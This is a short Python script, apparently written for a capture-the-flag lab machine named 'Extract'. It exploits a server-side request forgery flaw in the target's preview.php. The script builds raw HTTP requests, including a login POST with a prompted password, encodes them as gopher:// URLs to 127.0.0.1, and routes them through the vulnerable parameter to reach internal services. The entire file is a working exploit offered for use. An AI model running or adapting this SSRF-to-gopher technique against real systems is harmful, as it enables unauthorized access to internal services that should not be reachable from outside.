#!/usr/bin/env python3
"""Envie requisições HTTP internas pela prévia SSRF do laboratório Extract."""

import argparse
import getpass
from urllib.parse import quote, urlencode

import requests


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="IP da Lab Machine")
    parser.add_argument("port", type=int, help="porta do serviço interno")
    parser.add_argument("path", help="caminho interno começando com /")
    parser.add_argument("--method", default="GET")
    parser.add_argument("--header", action="append", default=[], help="cabeçalho Nome: valor")
    parser.add_argument("--body", default="", help="corpo da requisição")
    parser.add_argument("--form-user", help="usuário para login; solicita a senha sem eco")
    args = parser.parse_args()

    headers = [f"Host: 127.0.0.1:{args.port}", "Connection: close"]
    headers.extend(args.header)
    method = args.method
    body_text = args.body
    if args.form_user:
        if args.body:
            parser.error("--form-user e --body são mutuamente exclusivos")
        method = "POST"
        body_text = urlencode(
            {"username": args.form_user, "password": getpass.getpass("Senha: ")}
        )
        headers.append("Content-Type: application/x-www-form-urlencoded")
    body = body_text.encode()
    if body:
        headers.append(f"Content-Length: {len(body)}")
    raw = (
        f"{method} {args.path} HTTP/1.1\r\n"
        + "\r\n".join(headers)
        + "\r\n\r\n"
        + body_text
    )
    # requests codifica a query; quote() codifica os bytes para o gopher do curl.
    encoded = quote(raw, safe="")
    gopher = f"gopher://127.0.0.1:{args.port}/_{encoded}"
    response = requests.get(
        f"http://{args.target}/preview.php",
        params={"url": gopher},
        timeout=15,
    )
    print(response.text)


if __name__ == "__main__":
    main()
